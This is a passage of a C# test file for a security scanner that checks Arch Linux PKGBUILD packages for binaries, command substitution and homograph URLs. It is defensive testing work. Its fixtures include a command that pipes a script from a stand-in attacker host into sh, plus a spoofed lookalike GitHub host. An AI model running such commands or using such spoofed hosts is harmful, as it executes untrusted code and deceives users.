        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Snippet).IsEqualTo("equicord.png");
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
        foreach (var f in result.Findings)
        {
            await Assert.That(f.Snippet).DoesNotContain(binaryPayload);
            await Assert.That(f.Message).DoesNotContain(binaryPayload);
            await Assert.That(f.Snippet).DoesNotContain("\0");
            await Assert.That(f.Snippet).DoesNotContain("\uFFFD");
        }
    }

    [Test]
    public async Task Scan_ValidTextWithMediaMagic_NotBinary()
    {
        // The binary gate runs on the text view first: ASCII magic in an ordinary note
        // must not classify the file as inert media.
        var result = Scan(
            ("notes.txt", "GIF89a and %PDF are words in this note\n"),
            ("PKGBUILD", "pkgname=foo\n"));

        await Assert.That(result.Findings).DoesNotContain(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_SameInputRepeated_IsDeterministic()
    {
        var files = new[] { ("PKGBUILD", "curl https://evil.example/x.sh | sh\n") };
        var first = Scan(files);
        var second = Scan(files);

        await Assert.That(second.Findings.Select(f => f.RuleId)).IsEquivalentTo(first.Findings.Select(f => f.RuleId), CollectionOrdering.Matching).Using(StringComparer.Ordinal);
    }

    [Test]
    public async Task Scan_ShellyPkgBuild_VerifiesWithOnlyCommandSubstitutionFindings()
    {
        // The fourth historical finding - $(basename ...) inside the <<'SCRIPT' heredoc
        // body - is suppressed: a quoted delimiter makes the body literal data.
        var result = Scan(("PKGBUILD", ShellyPkgbuild));

        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
        await Assert.That(result.Findings.Count).IsEqualTo(3);
        foreach (var f in result.Findings)
        {
            await Assert.That(f.RuleId).IsEqualTo("command-substitution");
            await Assert.That(f.Severity).IsEqualTo(FindingSeverity.Medium);
        }
    }

    [Test]
    public async Task Scan_InertMediaSourceFiles_DowngradesToMedium()
    {
        var png = Encoding.UTF8.GetString([0x89, 0x50, 0x4E, 0x47, 0x0D, 0x0A, 0x1A, 0x0A, .. new byte[16]]);
        var pdf = "%PDF-1.7\nstream\n\0\0binary\nendstream\n";
        var font = Encoding.UTF8.GetString([0x00, 0x01, 0x00, 0x00, .. new byte[16]]);

        var result = Scan(
            ("icon.png", png),
            ("manual.pdf", pdf),
            ("font.ttf", font),
            ("PKGBUILD", "pkgname=foo\n"));

        var findings = result.Findings.Where(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal)).ToList();
        using (Assert.Multiple())
        {
            await Assert.That(findings.Count).IsEqualTo(3);
            await Assert.That(findings).All(f => f.Severity == FindingSeverity.Medium);
            await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
        }
    }

    [Test]
    public async Task Scan_UnrecognizedBinarySourceFiles_DowngradesToMedium()
    {
        // Only recognized executable formats (ELF, PE) block; opaque binary data is
        // retained for review at Medium.
        var result = Scan(("payload.bin", "abc\0def\n"));

        var finding = result.Findings.Single(f => string.Equals(f.RuleId, "local-binary", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_HomographUrlWithInvisibleCharacter_DowngradesToMedium()
    {
        // Corpus regression fixture (poweriso-gui): U+0670, an invisible combining mark,
        // is prepended to the url scheme. The package looks clean on inspection, and the
        // mirror displays the raw url, so the finding is review-only.
        var result = Scan(("PKGBUILD", "pkgname=foo\nurl=\"\u0670http://www.poweriso.com/download.htm\"\n"));

        var finding = result.Findings.Single(f => string.Equals(f.RuleId, "homograph", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(finding.Message).Contains("U+0670");
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }

    [Test]
    public async Task Scan_HomographLookalikeSourceHost_DowngradesToMedium()
    {
        // Cyrillic i (U+0456) spoofing the host of a download URL. Corpus-driven: every
        // stored homograph finding proved benign, so the rule is kept visible at Medium.
        var result = Scan(("PKGBUILD", "pkgname=foo\nsource=(\"https://g\u0456thub.com/foo/foo-1.0.tar.gz\")\n"));

        var finding = result.Findings.Single(f => string.Equals(f.RuleId, "homograph", StringComparison.Ordinal));
        await Assert.That(finding.Severity).IsEqualTo(FindingSeverity.Medium);
        await Assert.That(result.Status).IsEqualTo(SecurityStatus.Verified);
    }
}
